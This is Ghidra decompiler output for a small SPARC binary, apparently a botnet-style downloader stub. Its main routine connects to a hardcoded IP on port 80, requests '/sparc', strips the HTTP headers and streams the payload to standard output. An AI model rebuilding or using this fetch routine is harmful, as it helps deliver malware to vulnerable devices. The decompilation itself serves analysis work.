/*
 * Decompilato con Ghidra 11.4.3
 * Programma: stubb28ba2fa.bin
 * Architettura: sparc:BE:32:default
 * Filtro funzioni: .*
 */

// ---- FUN_00010094 @ 00010094 ----

uint FUN_00010094(int param_1,uint param_2,uint param_3,uint param_4)

{
  return (param_2 & 0xff) << 0x10 | param_4 & 0xff | param_1 << 0x18 | (param_3 & 0xff) << 8;
}


// ---- FUN_000100bc @ 000100bc ----

/* WARNING: Removing unreachable block (ram,0x000100bc) */
/* WARNING: Removing unreachable block (ram,0x000100d4) */

undefined8 FUN_000100bc(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_14;
  undefined4 local_10;
  undefined4 local_c;
  
  uVar1 = 0xce;
  local_14 = param_1;
  local_10 = param_2;
  local_c = param_3;
  FUN_00010268(0xce,3,&local_14);
  return CONCAT44(param_2,uVar1);
}


// ---- FUN_000100e4 @ 000100e4 ----

void FUN_000100e4(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  FUN_00010268(4,param_1,param_2,param_3);
  return;
}


// ---- FUN_00010108 @ 00010108 ----

void FUN_00010108(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  FUN_00010268(3,param_1,param_2,param_3);
  return;
}


// ---- FUN_0001012c @ 0001012c ----

/* WARNING: Removing unreachable block (ram,0x0001012c) */
/* WARNING: Removing unreachable block (ram,0x00010144) */

undefined8 FUN_0001012c(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  undefined4 local_14;
  undefined4 local_10;
  undefined4 local_c;
  
  uVar1 = 0xce;
  local_14 = param_1;
  local_10 = param_2;
  local_c = param_3;
  FUN_00010268(0xce,1,&local_14);
  return CONCAT44(param_2,uVar1);
}


// ---- FUN_00010154 @ 00010154 ----

/* WARNING: Removing unreachable block (ram,0x000101c0) */
/* WARNING: Removing unreachable block (ram,0x000101f4) */
/* WARNING: Removing unreachable block (ram,0x00010240) */
/* WARNING: Removing unreachable block (ram,0x00010154) */
/* WARNING: Removing unreachable block (ram,0x00010228) */
/* WARNING: Removing unreachable block (ram,0x000101d4) */
/* WARNING: Removing unreachable block (ram,0x000101b0) */
/* WARNING: Removing unreachable block (ram,0x0001019c) */

undefined8 FUN_00010154(undefined4 param_1,undefined4 param_2)

{
  char cVar1;
  char *pcVar2;
  undefined4 uVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  undefined1 auStack_11c [256];
  undefined2 local_1c;
  undefined2 local_1a;
  undefined4 local_18;
  char local_9 [9];
  
  iVar5 = 0;
  pcVar2 = "sparc";
  while (cVar1 = *pcVar2, pcVar2 = pcVar2 + 1, cVar1 != '\0') {
    iVar5 = iVar5 + 1;
  }
  local_1c = 2;
  local_1a = 0x50;
  uVar3 = 0x52;
  FUN_00010094(0x52,0x27,0x9b,0xa9);
  iVar4 = 2;
  local_18 = uVar3;
  FUN_0001012c(2,1,0);
  FUN_000100bc();
  FUN_000100e4(iVar4,"GET /sparc HTTP/1.0\r\n\r\n",iVar5 + 0x12);
  uVar6 = 0;
  do {
    iVar5 = iVar4;
    FUN_00010108(iVar4,local_9,1);
    if (iVar5 != 1) break;
    uVar6 = uVar6 << 8 | (int)local_9[0];
  } while (uVar6 != 0xd0a0d0a);
  while (iVar5 = iVar4, FUN_00010108(iVar4,auStack_11c,0x100), 0 < iVar5) {
    FUN_000100e4(1,auStack_11c,iVar5);
  }
  return CONCAT44(param_2,param_1);
}


// ---- entry @ 00010258 ----

void entry(void)

{
  FUN_00010154();
  return;
}


// ---- FUN_00010268 @ 00010268 ----

/* WARNING: Removing unreachable block (ram,0x00010298) */

undefined8
FUN_00010268(undefined4 param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4,
            undefined4 param_5,undefined4 param_6)

{
  code *pcVar1;
  undefined4 *puVar2;
  undefined4 unaff_l0;
  undefined4 unaff_l1;
  undefined4 unaff_l3;
  undefined4 unaff_l4;
  undefined4 unaff_l5;
  undefined4 unaff_l6;
  undefined4 unaff_l7;
  undefined4 unaff_i0;
  undefined4 unaff_i1;
  undefined4 unaff_i2;
  undefined4 unaff_i3;
  undefined4 unaff_i4;
  undefined4 unaff_i5;
  undefined4 unaff_fp;
  undefined4 unaff_i7;
  undefined1 in_i_cf;
  bool bVar3;
  int in_CWP;
  
  bVar3 = true;
  pcVar1 = (code *)sw_trap(0x10);
  (*pcVar1)(param_2,param_3,param_4,param_5,param_6);
  if ((bool)in_i_cf) {
    if (!bVar3) {
      *(undefined4 *)(in_CWP * 0x40 + 0x8000) = unaff_i0;
      *(undefined4 *)((in_CWP * 0x10 + 1) * 4 + 0x8000) = unaff_i1;
      *(undefined4 *)((in_CWP * 0x10 + 2) * 4 + 0x8000) = unaff_i2;
      *(undefined4 *)((in_CWP * 0x10 + 3) * 4 + 0x8000) = unaff_i3;
      *(undefined4 *)((in_CWP * 0x10 + 4) * 4 + 0x8000) = unaff_i4;
      *(undefined4 *)((in_CWP * 0x10 + 5) * 4 + 0x8000) = unaff_i5;
      *(undefined4 *)((in_CWP * 0x10 + 6) * 4 + 0x8000) = unaff_fp;
      *(undefined4 *)((in_CWP * 0x10 + 7) * 4 + 0x8000) = unaff_i7;
      *(undefined4 *)((in_CWP * 0x10 + 8) * 4 + 0x8000) = unaff_l0;
      *(undefined4 *)((in_CWP * 0x10 + 9) * 4 + 0x8000) = unaff_l1;
      *(undefined4 *)((in_CWP * 0x10 + 10) * 4 + 0x8000) = unaff_l3;
      *(undefined4 *)((in_CWP * 0x10 + 0xb) * 4 + 0x8000) = unaff_l3;
      *(undefined4 *)((in_CWP * 0x10 + 0xc) * 4 + 0x8000) = unaff_l4;
      *(undefined4 *)((in_CWP * 0x10 + 0xd) * 4 + 0x8000) = unaff_l5;
      *(undefined4 *)((in_CWP * 0x10 + 0xe) * 4 + 0x8000) = unaff_l6;
      *(undefined4 *)((in_CWP * 0x10 + 0xf) * 4 + 0x8000) = unaff_l7;
    }
    puVar2 = param_2;
    FUN_000102b4();
    *puVar2 = param_2;
    return CONCAT44(param_3,0xffffffff);
  }
  return CONCAT44(param_3,param_2);
}


// ---- __sparc_get_pc_thunk.l7 @ 000102ac ----

void __sparc_get_pc_thunk_l7(void)

{
  return;
}


// ---- FUN_000102b4 @ 000102b4 ----

/* WARNING: Removing unreachable block (ram,0x000102b4) */
/* WARNING: Removing unreachable block (ram,0x000102bc) */

undefined8 FUN_000102b4(undefined4 param_1,undefined4 param_2)

{
  __sparc_get_pc_thunk_l7();
  return CONCAT44(param_2,Elf32_Phdr_ARRAY_00010034[0].p_paddr);
}


